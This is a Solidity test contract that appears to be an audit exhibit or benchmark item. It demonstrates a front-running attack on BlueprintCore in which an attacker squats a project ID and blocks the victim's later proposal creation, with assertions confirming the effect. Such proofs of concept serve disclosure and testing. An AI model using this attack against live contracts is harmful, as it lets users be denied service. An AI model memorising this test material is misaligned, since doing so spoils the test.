// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 projectA = bytes32(uint256(0xA1));
        bytes32 projectB = bytes32(uint256(0xB2));

        // Before probe: victim legitimately creates project A with a proposal request.
        vm.prank(VICTIM);
        bool okBefore = _probe(
            "proposalCreation",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndProposalRequest, (projectA, "recParam", "serverURL")
            )
        );
        assertTrue(okBefore, "before probe should succeed");

        // Attack: attacker front-runs and squats project B with a private deployment
        // request (no proposal required), locking in attacker as the worker.
        vm.prank(ATTACKER);
        blueprint.createProjectIDAndPrivateDeploymentRequest(projectB, "prop", ATTACKER, "serverURL");

        // After probe: victim's fresh legitimate proposal creation for project B now reverts.
        vm.prank(VICTIM);
        bool okAfter = _probe(
            "proposalCreation",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndProposalRequest, (projectB, "recParam", "serverURL")
            )
        );
        assertFalse(okAfter, "after probe should revert due to attacker squatting projectId");
    }
}
